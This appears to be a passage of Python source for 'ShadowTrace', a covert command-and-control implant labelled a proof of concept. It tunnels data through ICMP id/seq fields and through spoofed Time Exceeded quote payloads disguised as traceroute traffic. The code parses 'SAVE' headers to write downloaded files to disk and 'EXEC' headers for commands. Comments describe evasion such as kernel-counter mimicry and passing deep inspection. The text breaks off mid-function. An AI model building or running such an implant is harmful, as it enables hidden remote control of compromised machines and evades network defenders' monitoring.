#!/usr/bin/env python3
"""
ShadowTrace - Client / Implant (quote-carrier PoC)
=================================================
Design: quote-carrier PoC (see README for an overview).  The final goal is
to prove that the MANDATORY Time Exceeded quote is a viable data carrier;
machinery is minimized to a four-role scheme (identity / position
/ flag / data) on the frozen carrier fields.

  Carrier (P1 -- three places only):
    client -> server : ICMP.id + ICMP.seq (32bit/probe)
        ICMP.id (16bit) = [flag 2bit | pos 14bit]
            flag: 0 REQ / 1 DATA / 2 FIN / 3 PAD
            pos : position, 14bit, CONTINUOUS across runs (independent
                  counters for the downstream chunks and the upstream words)
        ICMP.seq per flag:
            REQ : 0 (fixed) -- ONLY the transfer-head poll probe (badge)
                                  carries seq = 0x5354
            DATA: pure 2B upstream word
            FIN : md5-short 16bit tag of the whole upstream word stream
            PAD : monotonic counter (OS-counter mimicry; non-carrier)
    server -> client : the QUOTE PAYLOAD of the Time Exceeded (520B chunk =
      the RFC 1812 theoretical-max data part),
      the quote header being a COMPLETE mirror of the probe (P4: passes
      quote-vs-request deep inspection by construction).  The TE outer
      unused 4B are ZERO (nothing is carried there -- no fb word).

  The added machinery of earlier drafts is GONE: no session nonce, no fb word, no BOUND
  vocabulary, no REWIND, no type bits, no window state, no adoption round
  trip, no SPOOF clamp.  Adoption = the single badge probe; positions are
  DECLARED by the probe (id.pos) and served statelessly; retransmits of the
  same position are idempotent overwrites; 3 losses on one position = clean
  abort (resume on the next poll, rounded to the run boundary).

  Run = one complete `tracert -h 30` scan (spec 5.1):
      TTL 1 .. real_base      real routers (0xDEAD probes, kernel TEs)
      TTL real_base+1 .. 29   the spoofed walk (C2 probes + 0xDEAD pads)
      TTL 30                  marker row (0xDEAD x3, Echo Replies) -- the
                              existing marker rule lands there automatically
                              for a full run; a partial run's marker closes
                              right after its last walked hop (<= 30).
  Every run starts with the real-router prefix re-scan = "a new traceroute".

  Downstream: chunk 0 is an ASCII header -- "SAVE <name> <size> <md5>" (DL)
  or "EXEC <size>" (CMD) -- and the client finishes by byte accounting (no
  end-of-transfer signal exists).  The transfer head poll (badge) delivers
  chunk 0 itself; queue-empty polls are Echo-Replied (idle traceroute
  completing at the destination).

  Upstream: DATA words 2B each (statelessly declared positions), then one
  FIN probe [FIN|w] + tag; the server assembles on FIN, verifies the tag,
  prints, deletes the session.

  Spoof sources cycle through the server /24 (spec 5.3): run-internal
  uniqueness for ANY 4th octet d (253 candidates; wrap-safe; no clamp).

  Inherited frozen: the TX timing engine (sequential probes, 4000ms tick
  wait, 1000ms - RTT hop cool-down), 00x64 payload (guard 10), kernel-like
  +1 outer IP.id (guard 12), session-shared sniffer + L3 socket (guard 11),
  reverse TTL gradients, quiet-by-default CLI (--debug = legacy log).

Usage:
  sudo python3 client.py <C2_SERVER_IP> <REAL_HOPS> [POLL_INTERVAL_SEC]
      [--debug] [--spoof-exclude octets]
  <REAL_HOPS> = destination-inclusive hop count (= the traceroute output
  line count; measure with traceroute beforehand).  1..29: real_base =
  REAL_HOPS-1, walk hops = 29 - real_base >= 1.
"""

from scapy.all import IP, ICMP, Raw, conf, AsyncSniffer
from scapy.layers.inet import IPerror, ICMPerror
import subprocess
import struct
import math
import time
import queue
import threading
import secrets
import sys
import os
import hashlib
from datetime import datetime

BANNER_ART = r"""
   _____ __              __                    _________ 
  / ___// /_  ____ _____/ /___ _      __      / ____/__ \
  \__ \/ __ \/ __ `/ __  / __ \ | /| / /_____/ /    __/ /
 ___/ / / / / /_/ / /_/ / /_/ / |/ |/ /_____/ /___ / __/ 
/____/_/ /_/\__,_/\__,_/\____/|__/|__/      \____//____/ 
                                                         
"""


# ========== Color output ==========
class C:
    RED    = "\033[91m"; GREEN  = "\033[92m"; YELLOW = "\033[93m"
    BLUE   = "\033[94m"; CYAN   = "\033[96m"; RESET  = "\033[0m"; BOLD = "\033[1m"

# ========== Output verbosity ==========
# QUIET IS THE DEFAULT: result lines only (KEEP_TAGS).  --debug restores the
# legacy full-verbose log.  Wire format is untouched either way.  (frozen)
LOG_DEBUG = False
KEEP_TAGS = frozenset({"SES", "CLI", "EXEC", "EXIT", "CFG", "DLV"})

def set_debug(v: bool = True):
    global LOG_DEBUG
    LOG_DEBUG = v

def log(tag, msg, color=C.RESET):
    if not LOG_DEBUG and tag not in KEEP_TAGS:
        return
    ts = datetime.now().strftime("%H:%M:%S.%f")[:-3]
    print(f"{color}[{ts}] [{tag}]{C.RESET} {msg}")

# ========== Protocol constants (SPECIFICATION.md sec 2) ==========
FLAG_REQ  = 0     # id = [REQ | pos]: "send me chunk pos"   (seq = 0 / badge)
FLAG_DATA = 1     # id = [DATA| pos]: "here is word pos"    (seq = 2B word)
FLAG_FIN  = 2     # id = [FIN | w]  : transfer end          (seq = 16bit tag)
FLAG_PAD  = 3     # non-carrier probes (pad / idle / marker); 0xDEAD

FLAG_NAMES = ["REQ ", "DATA", "FIN ", "PAD "]

BADGE   = 0x5354   # "ST": transfer-head poll probe = (REQ, pos 0, seq 0x5354)
PAD_ID  = 0xDEAD   # the PAD representative (upper 2bit = 3 naturally)

MAX_HOPS        = 30     # tracert -h default (never changed)
DOWN_CHUNK_SIZE = 520    # quote-payload data per Time Exceeded (RFC 1812
                         # theoretical max: 576B outer IP - 56B headers; the
                         # TE quote area = 28B inner headers + this = 548B)
UP_WORD_SIZE    = 2      # ICMP.seq full width
POS_SPACE       = 0x3FFF + 1     # 14bit positions = 16384

# Probe payload (guard 10, frozen)
ICMP_PAYLOAD = b"\x00" * 64

# TX timing engine (frozen)
TRACERT_TIMEOUT_S  = 4.0
TRACERT_TICK_S     = 0.5
TRACERT_COOLDOWN_S = 1.0

# Retry budgets (sec 3.3: 3 consecutive failures = clean abort)
HOP_ATTEMPTS  = 3      # downstream per-position retry budget
UP_ATTEMPTS   = 3      # upstream per-position retry budget
MARKER_BURST  = 3      # marker row = full 3-probe hop shape (guard 6)


# ========== Carrier encode / decode (sec 2.1) ==========

def encode_id(flag: int, pos: int) -> int:
    """ICMP.id (16bit) = [flag 2bit][pos 14bit] (sec 2.1)."""
    return ((flag & 0x3) << 14) | (pos & 0x3FFF)

def decode_id(icmp_id: int) -> tuple[int, int]:
    return (icmp_id >> 14) & 0x3, icmp_id & 0x3FFF

def xfer_tag(data: bytes) -> int:
    """
    Upstream integrity tag (sec 2.2): md5 of the whole assembled word
    stream, shortened to the first 16bit.  No 0x5354 exclusion needed:
    the badge lives in REQ-seq space, FIN tags are unconstrained.
    """
    return struct.unpack(">H", hashlib.md5(data).digest()[:2])[0]


# ========== Spoof source cycle (sec 5.3) ==========

def build_spoof_cands(d: int, exclude: frozenset[int] = frozenset()) -> list[int]:
    """
    The server /24 candidates = {1..254} minus d itself (and any
    --spoof-exclude octets), as a d+1-starting ring.  253 entries (254 when
    d is 0/255, which are outside {1..254} anyway).  WALK_HOPS <= 29 < the
    candidate count => run-internal spoof sources are ALWAYS unique, for
    any d (no SPOOF clamp).
    """
    return [o for o in (list(range(d + 1, 255)) + list(range(1, d)))
            if o not in exclude]

def spoof_ip(prefix: str, cands: list[int], hop: int) -> str:
    return f"{prefix}.{cands[hop % len(cands)]}"


# ========== Quote extraction (frozen byte-offset primary) ==========

def inner_ip_header_offset(b: bytes) -> int:
    """Offset of the outer IPv4 header inside a sniffed frame (0 on L3)."""
    off = 0
    if len(b) >= 14 and b[12:14] == b"\x08\x00":      # Ethernet (L2 sniff)
        off = 14
    return off

def extract_inner_payload(pkt) -> bytes:
    """
    Time Exceeded inner payload.  (frozen -- byte-offset primary with the
    scapy>=2.8 RFC4884 extension mis-parse fallback chain.)
    """
    try:
        b = bytes(pkt)
        off = inner_ip_header_offset(b)
        if len(b) > off and (b[off] >> 4) == 4:           # outer IPv4
            icmp_off = off + (b[off] & 0x0F) * 4
            if len(b) > icmp_off and b[icmp_off] == 11:   # Time Exceeded
                q = icmp_off + 8                          # quoted IP start
                if len(b) >= q + 20 and (b[q] >> 4) == 4:
                    ihl_i = (b[q] & 0x0F) * 4
                    inner_len = struct.unpack(">H", b[q + 2:q + 4])[0]
                    dstart = q + ihl_i + 8                # payload start
                    if len(b) > dstart:
                        data = b[dstart:q + inner_len]
                        if data:
                            return data
    except Exception:
        pass
    try:
        if pkt.haslayer(IPerror) and pkt.haslayer(Raw):
            return bytes(pkt[Raw].load)
    except Exception:
        pass
    try:
        quoted = bytes(pkt[ICMP].payload)
        if len(quoted) > 28:
            return quoted[28:]
    except Exception:
        pass
    return b""

def inner_icmp_id(pkt) -> int:
    """ICMPerror.id of the quoted inner packet (frozen two-stage)."""
    try:
        if pkt.haslayer(IPerror) and pkt.haslayer(ICMPerror):
            return int(pkt[ICMPerror].id) & 0xFFFF
    except Exception:
        pass
    try:
        quoted = bytes(pkt[ICMP].payload)
        if len(quoted) >= 26:
            return int(struct.unpack(">H", quoted[24:26])[0])
    except Exception:
        pass
    return -1

def inner_icmp_seq(pkt) -> int:
    """ICMPerror.seq of the quoted inner echo request (frozen two-stage)."""
    try:
        if pkt.haslayer(IPerror) and pkt.haslayer(ICMPerror):
            return int(pkt[ICMPerror].seq) & 0xFFFF
    except Exception:
        pass
    try:
        quoted = bytes(pkt[ICMP].payload)
        if len(quoted) > 28:
            off = (quoted[0] & 0x0F) * 4 + 6
            if len(quoted) >= off + 2:
                return int(struct.unpack(">H", quoted[off:off + 2])[0])
    except Exception:
        pass
    return -1


# ========== Client main class ==========

class ShadowTraceClient:
    def __init__(self, c2_ip: str, real_hops: int, poll_interval: float = 5.0,
                 spoof_exclude: frozenset[int] = frozenset()):
        self.c2_ip = c2_ip
        self.poll_interval = poll_interval

        if not (1 <= real_hops <= MAX_HOPS - 1):
            log("CFG", f"ERROR: REAL_HOPS must be 1..{MAX_HOPS - 1} "
                       f"(got {real_hops}; walk hops = {MAX_HOPS - 1} - "
                       f"(REAL_HOPS-1) must stay >= 1)", C.RED)
            sys.exit(1)
        # REAL_HOPS is destination-inclusive (= the traceroute line count,
        # frozen argument semantics); real_base counts answering routers.
        self.real_hops = real_hops
        self.real_base = real_hops - 1
        self.walk_hops = (MAX_HOPS - 1) - self.real_base    # 29 - real_base
        self.cpw = self.walk_hops * 3                        # positions / run

        # Spoof source cycle (sec 5.3): computed once, shared by expectation.
        oct4 = int(c2_ip.split(".")[-1])
        self._spfx = ".".join(c2_ip.split(".")[:3])
        self._cands = build_spoof_cands(oct4, spoof_exclude)
        if spoof_exclude:
            log("CFG", f"Spoof exclude octets: {sorted(spoof_exclude)} "
                       f"({len(self._cands)} candidates)", C.RED)

        # Retained transfer state (resume after a clean abort, sec 3.3):
        self.rx: dict[int, bytes] = {}        # global pos -> chunk
        self.meta: tuple | None = None        # (mode, name, size, md5, total)
        self._dl: dict | None = None          # DL writer state (open fh)
        self._pending_result: bytes | None = None

        self._last_rtt = None
        # Kernel-counter mimicry (guard 12): outer IP.id = a per-destination
        # +1 counter (NOT a carrier).  Random kernel-like seed, +1 per packet.
        self._ipid = secrets.randbelow(0xFFFF)
        # PAD seq = monotonic counter (sec 2.2; OS-counter mimicry).
        self._pad_seq = secrets.randbelow(0xFFFF)
        # session-shared sniffer + shared L3 socket (guard 11, frozen)
        self._sniffer = None
        self._rx_queue: queue.Queue = None
        self._l3sock = None
        self.stats = {"sessions": 0, "commands_exec": 0, "tx_packets": 0,
                      "downloads": 0}

    # ---- Session-shared sniffer lifecycle (guard 11, frozen) ----

    def _sniffer_start(self):
        if self._sniffer is not None:
            return
        self._rx_queue = queue.Queue()
        ready = threading.Event()
        sniffer = AsyncSniffer(
            lfilter=lambda p: (p.haslayer(IP) and p.haslayer(ICMP)
                               and p[ICMP].type in (0, 11)),
            prn=lambda p: self._rx_queue.put((time.monotonic(), p)),
            store=False,
            started_callback=ready.set,
        )
        sniffer.start()
        ready.wait(timeout=2.0)
        self._sniffer = sniffer
        log("TRACE", "Shared sniffer up (session-lifetime; ICMP echo/TE only)", C.BLUE)

    def _sniffer_stop(self):
        if self._sniffer is not None:
            try:
                self._sniffer.stop()
            except Exception:
                pass
            self._sniffer = None
            self._rx_queue = None

    # ---- Non-carrier counters (guard 12 / sec 2.2) ----

    def _next_ipid(self) -> int:
        """Per-destination kernel-like +1 counter (guard 12).  Never carries
        session data; wraps at 16bit exactly like a kernel counter."""
        self._ipid = (self._ipid + 1) & 0xFFFF
        return self._ipid

    def _next_pad_seq(self) -> int:
        """Monotonic counter for every non-carrier (0xDEAD) probe (sec 2.2):
        pads, markers and the phase-1 traceroute probes all draw from it."""
        self._pad_seq = (self._pad_seq + 1) & 0xFFFF
        return self._pad_seq

    def _spoof(self, hop: int) -> str:
        return spoof_ip(self._spfx, self._cands, hop)

    # ---- Probe builders ----

    def _send_probe(self, ttl: int, icmp_id: int, seq: int):
        pkt = (IP(dst=self.c2_ip, ttl=ttl, id=self._next_ipid())
               / ICMP(type=8, code=0, id=icmp_id, seq=seq & 0xFFFF)
               / Raw(load=ICMP_PAYLOAD))
        self._l3sock.send(pkt)
        self.stats["tx_packets"] += 1

    def _sr1_echo(self, ttl: int, icmp_id: int, seq: int):
        """
        Checkpoint probe (pads / markers / FIN fallback): the probe is
        answered either by an Echo Reply from the C2 IP (the walk's
        destination-discovery row / idle rows) or by a quote-mirror Time
        Exceeded (a pad inside the walk's carrier region -- the fake router
        answers its whole row, sec 12.14).  Wait = the tick-quantized 4000ms
        window (frozen timing; per-probe shared-queue await, no per-probe
        socket -- guard 11).
        """
        t0 = time.monotonic()
        pkt = (IP(dst=self.c2_ip, ttl=ttl, id=self._next_ipid())
               / ICMP(type=8, code=0, id=icmp_id, seq=seq & 0xFFFF)
               / Raw(load=ICMP_PAYLOAD))
        self._l3sock.send(pkt)
        self.stats["tx_packets"] += 1
        deadline = self._tick_deadline(t0)
        while True:
            now = time.monotonic()
            if now >= deadline:
                self._last_rtt = None
                return None
            try:
                _, resp = self._rx_queue.get(timeout=min(deadline - now, 0.2))
            except queue.Empty:
                continue
            if not (resp.haslayer(IP) and resp.haslayer(ICMP)):
                continue
            ric = resp[ICMP]
            if ric.type == 0 and resp[IP].src == self.c2_ip \
                    and (ric.id & 0xFFFF) == (icmp_id & 0xFFFF) \
                    and (ric.seq & 0xFFFF) == (seq & 0xFFFF):
                self._last_rtt = time.monotonic() - t0
                return resp
            if ric.type == 11:
                qid, qseq = inner_icmp_id(resp), inner_icmp_seq(resp)
                if qid == (icmp_id & 0xFFFF) and qseq == (seq & 0xFFFF):
                    self._last_rtt = time.monotonic() - t0
                    return resp
            log("TRACE", f"   echo-wait: drop stale ICMP type={ric.type} "
                         f"src={resp[IP].src} seq=0x{(ric.seq if isinstance(ric.seq, int) else 0) & 0xFFFF:04x}", C.BLUE)

    def _send_pad(self, ttl: int, label: str = "pad"):
        """
        0xDEAD pad probe (flag=PAD, monotonic seq, sec 2.2): fills the
        remaining slots of a walked TTL row.  The row's answer comes from
        ONE host (real tracert row uniformity, sec 12.14): inside the
        carrier region the fake router answers with a quote-mirror TE; the
        walk's terminal discovery row (and idle rows) answer with Echo
        Replies.  `_sr1_echo` accepts both; a missing reply is decorative
        and never aborts anything.
        """
        seq = self._next_pad_seq()
        resp = self._sr1_echo(ttl, PAD_ID, seq)
        if resp is None:
            log("TRACE", f"   {label} TTL={ttl}: '*' (no Echo Reply by deadline)", C.BLUE)
        return resp

    # ---- TX timing engine (frozen) ----

    def _await_any_reply(self, pkt, want_seq: int, want_id: int):
        """Phase-1 sweep wait on the shared sniffer (frozen)."""
        t0 = time.monotonic()
        self._l3sock.send(pkt)
        deadline = self._tick_deadline(t0)
        while True:
            now = time.monotonic()
            if now >= deadline:
                return None
            try:
                _, p = self._rx_queue.get(timeout=min(deadline - now, 0.2))
            except queue.Empty:
                continue
            if p.haslayer(ICMP) and p[ICMP].type == 11:
                qs = inner_icmp_seq(p)
                if qs == want_seq or qs == -1:
                    return p
                log("TRACE", f"   phase1: drop stale Time Exceeded quoted-seq "
                             f"0x{qs:04x} (exp 0x{want_seq:04x}) src={p[IP].src}", C.BLUE)
                continue
            if p.haslayer(ICMP) and p[ICMP].type == 0:
                if ((p[ICMP].id & 0xFFFF) == (want_id & 0xFFFF)
                        and (p[ICMP].seq & 0xFFFF) == (want_seq & 0xFFFF)):
                    return p
                log("TRACE", f"   phase1: drop foreign Echo Reply "
                             f"src={p[IP].src} seq=0x{p[ICMP].seq & 0xFFFF:04x}", C.BLUE)
            else:
                log("TRACE", f"   phase1: drop unrelated packet src={p[IP].src}", C.BLUE)

    def _tick_deadline(self, t0: float) -> float:
        d = t0 + TRACERT_TIMEOUT_S - TRACERT_TICK_S
        return math.ceil(d / TRACERT_TICK_S) * TRACERT_TICK_S

    def _is_own_echo(self, p, icmp_id: int, seq: int) -> bool:
        try:
            return (p.haslayer(IP) and p.haslayer(ICMP) and p[ICMP].type == 0
                    and p[IP].src == self.c2_ip
                    and (p[ICMP].id & 0xFFFF) == (icmp_id & 0xFFFF)
                    and (p[ICMP].seq & 0xFFFF) == (seq & 0xFFFF))
        except Exception:
            return False

    def _await_reply(self, deadline: float, te_pred, icmp_id: int, seq: int,
                     label: str = "probe"):
        """
        Pull the next reply for THIS probe from the shared queue until the
        tick deadline; a structurally matching Time Exceeded (te_pred) or an
        own Echo Reply ends the wait.  Anything else is dropped (stale /
        unrelated, frozen semantics -- no late accumulation).
        """
        while True:
            now = time.monotonic()
            if now >= deadline:
                return None, None
            try:
                _, p = self._rx_queue.get(timeout=min(deadline - now, 0.2))
            except queue.Empty:
                continue
            if te_pred(p):
                return "TE", p
            if p.haslayer(ICMP) and p[ICMP].type == 11:
                continue
            if p.haslayer(ICMP) and p[ICMP].type == 0:
                if self._is_own_echo(p, icmp_id, seq):
                    return "ECHO", p
                log("TRACE", f"   {label}: drop foreign Echo Reply "
                             f"src={p[IP].src} seq=0x{p[ICMP].seq & 0xFFFF:04x}", C.BLUE)
            else:
                log("TRACE", f"   {label}: drop stale/unrelated packet "
                             f"src={p[IP].src}", C.BLUE)

    def _send_wait(self, ttl: int, icmp_id: int, seq: int, te_pred,
                   label: str = "probe"):
        """
        One sequential tracert probe (frozen timing): send, wait the reply until
        the tick deadline, return ('TE', pkt) / ('ECHO', pkt) / (None, None).
        The caller fires the next probe immediately (<1ms) with NO sleep.
        """
        t0 = time.monotonic()
        self._send_probe(ttl, icmp_id, seq)
        kind, pkt = self._await_reply(self._tick_deadline(t0), te_pred,
                                      icmp_id, seq, label)
        if pkt is None:
            self._last_rtt = None
            log("TRACE", f"   {label}: '*' (no reply by tick deadline "
                         f"{TRACERT_TIMEOUT_S:.1f}s)", C.BLUE)
            return None, None
        self._last_rtt = time.monotonic() - t0
        return kind, pkt

    def _hop_cooldown(self) -> None:
        """tracert-spec sec 3.2 (frozen): cool-down = 1000ms - last RTT
        between TTL sweeps; skipped on timeout / RTT >= 1000ms / checkpoints."""
        rtt = self._last_rtt
        if rtt is None or rtt >= TRACERT_COOLDOWN_S:
            return
        rem = TRACERT_COOLDOWN_S - rtt
        if rem > 0:
            log("TRACE", f"   cool-down: sleep {rem*1000:.0f}ms (1000 - last RTT "
                         f"{rtt*1000:.0f}ms)", C.BLUE)
            time.sleep(rem)

    # ---- Time Exceeded acceptance predicate (sec 2.4) ----

    def _te_pred(self, expected_src: str, icmp_id: int, seq: int):
        """
        Quote-fidelity acceptance for ONE probe (sec 2.4 -- shared by REQ,
        DATA and FIN walks):
          1. outer ICMP type == 11
          2. outer IP.src == expected spoof (cyclic /24, sec 5.3)
          3. inner quote id  == this probe's ICMP.id     (complete mirror)
          4. inner quote seq == this probe's ICMP.seq
        The outer unused 4B are expected ZERO (no fb word); they are
        verified offline by the checker, not here (nothing is decoded from
        them).  The outer IP.id is deliberately NOT checked: it is a
        guard-12 pure mimicry field (kernel counter), never a carrier.
        """
        def _f(p):
            try:
                if not (p.haslayer(IP) and p.haslayer(ICMP) and p[ICMP].type == 11):
                    return False
                if p[IP].src != expected_src:
                    log("RX", f"DROP TE src={p[IP].src}(exp {expected_src}) sec2.4#2", C.RED)
                    return False
                qid = inner_icmp_id(p)
                qseq = inner_icmp_seq(p)
                if qid != (icmp_id & 0xFFFF) or qseq != (seq & 0xFFFF):
                    log("RX", f"DROP TE quote fidelity: qid=0x{qid & 0xFFFF:04x} "
                              f"(exp 0x{icmp_id & 0xFFFF:04x}) qseq=0x{qseq & 0xFFFF:04x} "
                              f"(exp 0x{seq & 0xFFFF:04x}) sec2.4#3/4", C.RED)
                    return False
                return True
            except Exception:
                return False
        return _f

    # ---- Phase 1: traceroute mimicry stream (frozen timing / spec sec 5.1) ----

    def _phase1_real_probes(self, label: str = "Phase 1") -> int:
        """
        The real-router prefix re-scan (sec 5.1): TTL 1..real_base,
        PROBES_PER_TTL 0xDEAD pings each (monotonic pad seq), answered by
        the real routers' kernel Time Exceeded messages.  Used as the
        session startup sweep AND as every run's prefix (a run = a new
        traceroute).
        """
        if self.real_base < 1:
            log("TRACE", f"{label}: no real-router prefix (REAL_HOPS={self.real_hops} "
                         f"= direct link; C2 answers at TTL 1)", C.BLUE)
            return self.real_base
        log("TRACE", f"{label}: traceroute probes TTL 1~{self.real_base} "
                     f"(3 probes/TTL)", C.BLUE)
        for ttl in range(1, self.real_base + 1):
            got_te = False
            got_echo = False
            for probe in range(1, 4):
                t0 = time.monotonic()
                seq = self._next_pad_seq()
                # kernel-counter IP.id (guard 12); the prefix probes are not
                # C2-carrier, the server only reads icmp.id/seq
                resp = self._await_any_reply(
                    (IP(dst=self.c2_ip, ttl=ttl, id=self._next_ipid())
                     / ICMP(type=8, code=0, id=PAD_ID, seq=seq)
                     / Raw(load=ICMP_PAYLOAD)),
                    want_seq=seq, want_id=PAD_ID)
                self.stats["tx_packets"] += 1
                if resp and resp.haslayer(ICMP):
                    ttype = resp[ICMP].type
                    rtt = time.monotonic() - t0
                    self._last_rtt = rtt
                    name = {0: "EchoReply", 11: "TimeExceeded"}.get(ttype, f"type={ttype}")
                    log("TRACE", f"  TTL={ttl:2d}  probe={probe}  {resp[IP].src}  "
                                 f"({name}, {rtt*1000:.2f}ms)", C.BLUE)
                    if ttype == 11:
                        got_te = True
                    elif ttype == 0:
                        got_echo = True
                else:
                    self._last_rtt = None
                    log("TRACE", f"  TTL={ttl:2d}  probe={probe}  *  "
                                 f"(no reply by tick deadline)", C.BLUE)
            if not got_te:
                if got_echo:
                    log("TRACE", f"  TTL={ttl:2d}: EchoReply instead of Time Exceeded -- "
                                 f"destination (C2) is closer than declared: "
                                 f"REAL_HOPS={self.real_hops} as argument looks too large",
                        C.YELLOW)
                else:
                    log("TRACE", f"  TTL={ttl:2d}: no Time Exceeded -- topology mismatch? "
                                 f"(REAL_HOPS={self.real_hops} as argument)", C.YELLOW)
            self._hop_cooldown()
        return self.real_base

    # ---- Transfer-head badge poll (sec 3.1 step 1) ----

    def _poll_badge(self):
        """
        Badge poll probe ([REQ|0], seq=0x5354) at walk hop 0.  Returns
        ("TE", pkt) with chunk 0 (work available, session adopted),
        "ECHO" (queue empty: idle traceroute completing at the destination)
        or None (3 timeouts -> quiet abort, retry on the next poll).
        A lost chunk-0 TE re-badges; the server re-delivers chunk 0
        (idempotent) or adopts then.
        """
        ttl = self.real_base + 1
        icmp_id, seq = encode_id(FLAG_REQ, 0), BADGE
        te_pred = self._te_pred(self._spoof(0), icmp_id, seq)
        for attempt in range(1, HOP_ATTEMPTS + 1):
            if attempt > 1:
                log("TX", f"Badge poll resend ({attempt}/{HOP_ATTEMPTS})", C.YELLOW)
            kind, pkt = self._send_wait(ttl, icmp_id, seq, te_pred, label="badge poll")
            if kind == "TE":
                log("TRACE", f"   badge poll: TE (chunk 0) in "
                             f"{self._last_rtt * 1000:.2f}ms -- session adopted", C.BLUE)
                return "TE", pkt
            if kind == "ECHO":
                log("TRACE", f"   badge poll: Echo Reply from {pkt[IP].src} "
                             f"(destination alive, queue empty -> idle)", C.BLUE)
                return "ECHO"
        return None

    def _badge_row_fill(self, total: int) -> None:
        """
        Complete the badge poll's 3-probe row (walk hop 0) when the REQ walk
        does not start at run 0 slot 1 (resume beyond run 0, or the walk is
        already finished): idempotent REQ re-requests for slots inside the
        transfer, 0xDEAD pads beyond it (sec 2.3 walk shape).
        """
        ttl = self.real_base + 1
        for slot in (1, 2):
            if slot < total:
                icmp_id, seq = encode_id(FLAG_REQ, slot), 0
                te_pred = self._te_pred(self._spoof(0), icmp_id, seq)
                kind, pkt = self._send_wait(ttl, icmp_id, seq, te_pred,
                                            label=f"badge row slot {slot}")
                if kind == "TE":
                    self.rx[slot] = extract_inner_payload(pkt)   # idempotent
                elif kind == "ECHO":
                    log("TRACE", f"   badge row slot {slot}: Echo Reply (ignored)", C.BLUE)
            else:
                self._send_pad(ttl, label=f"badge row slot {slot}")

    # ---- Transfer header (sec 3.2) ----

    def _reset_transfer_state(self):
        if self._dl is not None and self._dl.get("fh"):
            try:
                self._dl["fh"].close()
            except Exception:
                pass
        self._dl = None
        self._pending_result = None
        self.meta = None
        self.rx = {}

    def _absorb_chunk0(self, payload: bytes) -> bool:
        """
        Chunk 0 = the ASCII transfer header (sec 3.2): "SAVE <name> <size>
        <md5>" (DL) or "EXEC <size>" (CMD).  Parses the total chunk count
        for the receiver-side byte accounting.  A header DIFFERENT from the
        retained one resets the resume state (a new/different transfer);
        an identical header keeps it (resume; the chunk-0 overwrite is
        idempotent).
        """
        self.rx[0] = payload
        try:
            line = payload.split(b"\n", 1)[0].decode("ascii").rstrip("\r")
            if line.startswith("SAVE "):
                parts = line.split(" ")
                if len(parts) != 4:
                    raise ValueError("SAVE header needs 4 fields")
                name = os.path.basename(parts[1].replace("\\", "/")) or "dl.out"
                size = int(parts[2])
                md5hex = parts[3].lower()
                if size < 0 or len(md5hex) != 32 or \
                   any(ch not in "0123456789abcdef" for ch in md5hex):
                    raise ValueError("bad size/md5 field")
                mode = "DL"
            elif line.startswith("EXEC "):
                size = int(line.split(" ")[1])
                if size < 0:
                    raise ValueError("negative size")
                name, md5hex, mode = None, None, "CMD"
            else:
                raise ValueError(f"unknown header {line[:40]!r}")
            if size > (POS_SPACE - 1) * DOWN_CHUNK_SIZE:
                raise ValueError(f"size {size} exceeds the 14bit pos space")
            total = 1 + (size + DOWN_CHUNK_SIZE - 1) // DOWN_CHUNK_SIZE
        except Exception as exc:
            log("TRACE", f"Transfer header parse failed ({exc}); clean abort.", C.YELLOW)
            return False

        meta = (mode, name, size, md5hex, total)
        if meta != self.meta:
            self._reset_transfer_state()
            self.meta = meta
            self.rx = {0: payload}
            if mode == "DL":
                self._dl = {"name": name, "size": size, "want": md5hex,
                            "total": total, "next_chunk": 1, "pos": 0,
                            "fh": open(name, "wb"), "md5": hashlib.md5()}
                log("TRACE", f"DL header: '{name}' {size}B md5={md5hex} "
                             f"({total} chunks incl. header) -> streaming write", C.CYAN)
            else:
                log("TRACE", f"CMD header: {size}B command in {total} chunks "
                             f"(incl. header)", C.CYAN)
        else:
            log("TRACE", "Badge re-delivered chunk 0 (resume); retained state kept.", C.BLUE)
        return True

    # ---- Downstream: REQ walk (sec 3.1 step 2 / sec 5) ----

    def _downstream_transfer(self, total: int) -> bool:
        """
        Run chain over the DECLARED global positions.  Resume rounds to the
        run boundary (sec 3.3): the run containing the contiguous receive
        front is re-walked from its first slot (idempotent overwrites,
        re-receive <= 1 run).
        """
        front = 0
        while front in self.rx:
            front += 1
        start_run = front // self.cpw
        last_run = (total - 1) // self.cpw
        if start_run > 0:
            self._badge_row_fill(total)     # the walk leaves run 0's row short
        for r in range(start_run, last_run + 1):
            if r > 0:
                # every run after the first is a complete traceroute of its
                # own -> real-router prefix first (sec 5.1)
                self._phase1_real_probes(label=f"Downstream run {r} prefix")
            log("TRACE", f"Downstream run {r} (walk hops {self.walk_hops} x "
                         f"{3} probes)", C.CYAN)
            if not self._downstream_run(r, total):
                return False
            if self._dl is not None:
                self._flush_dl()
        return True

    def _downstream_run(self, r: int, total: int) -> bool:
        """
        One downstream run (sec 5.1): REQ probes for the run's positions
        (statelessly declared, idempotent), the last walked hop completed
        with 0xDEAD pads, then the marker row (0xDEAD x3, Echo Replies).
        The marker TTL follows the frozen rule real_base + (end_k//3) + 2,
        which lands on TTL 30 automatically for a full run.  A marker is
        PURE mimicry (no server state) -- an unconfirmed marker never
        aborts.  3 losses on one position = clean abort (sec 3.3).
        """
        lo = r * self.cpw
        hi = min(lo + self.cpw, total)
        start = lo + 1 if r == 0 else lo     # chunk 0 arrives via the badge
        prev_hop = None
        for p in range(start, hi):
            k = p % self.cpw
            hop = k // 3
            ttl = self.real_base + hop + 1           # <= 29 (sec 5.2)
            if prev_hop is not None and hop != prev_hop:
                self._hop_cooldown()
            prev_hop = hop
            expected = self._spoof(hop)
            icmp_id, seq = encode_id(FLAG_REQ, p), 0
            te_pred = self._te_pred(expected, icmp_id, seq)
            got = False
            for attempt in range(1, HOP_ATTEMPTS + 1):
                if attempt > 1:
                    log("TX", f"Run {r} REQ pos={p} resend ({attempt}/{HOP_ATTEMPTS})",
                        C.YELLOW)
                kind, pkt = self._send_wait(ttl, icmp_id, seq, te_pred,
                                            label=f"REQ pos={p}")
                if kind == "TE":
                    payload = extract_inner_payload(pkt)
                    self.rx[p] = payload
                    log("TRACE", f"   REQ pos={p}: TE (chunk {len(payload)}B) in "
                                 f"{self._last_rtt * 1000:.2f}ms", C.BLUE)
                    got = True
                    break
                if kind == "ECHO":
                    log("TRACE", f"   REQ pos={p}: Echo Reply from {pkt[IP].src} "
                                 f"(not a Time Exceeded, ignored)", C.BLUE)
            if not got:
                log("TRACE", f"REQ pos={p} lost {HOP_ATTEMPTS}x. Clean abort "
                             f"(resume on next poll).", C.RED)
                return False
        # ---- run tail: pads + marker (pure mimicry) ----
        k_end = (hi - 1) % self.cpw
        hop_end = k_end // 3
